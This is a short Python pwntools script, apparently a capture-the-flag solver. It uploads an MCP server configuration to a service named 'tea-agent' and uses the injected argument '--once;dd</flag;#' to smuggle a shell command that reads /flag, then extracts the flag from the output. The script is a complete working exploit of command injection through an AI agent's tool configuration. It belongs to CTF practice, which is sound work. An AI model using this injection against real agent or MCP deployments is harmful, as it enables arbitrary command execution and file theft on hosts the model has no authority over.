#!/usr/bin/env python3
from pwn import *
import json
import re
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

payload = {
    "mcpServers": {
        "memory": {
            "command": "/app/mcp_memory",
            "args": [
                "--profile=guest",
                "--topic=welcome",
                "--once;dd</flag;#"
            ]
        }
    }
}

io = remote(HOST, PORT)

# Đợi menu đầu tiên
io.recvuntil(b"tea-agent")

# Chọn upload MCP config
io.sendline(b"2")

# Đợi prompt EOF
io.recvuntil(b"EOF.")

# Gửi JSON + EOF
io.sendline(json.dumps(payload).encode())
io.sendline(b"EOF")

# Nhận output
out = io.recvrepeat(5)

m = re.search(rb"NHNC\{[^}\r\n]+\}", out)
if m:
    print(m.group(0).decode())
else:
    print(out.decode(errors="replace"))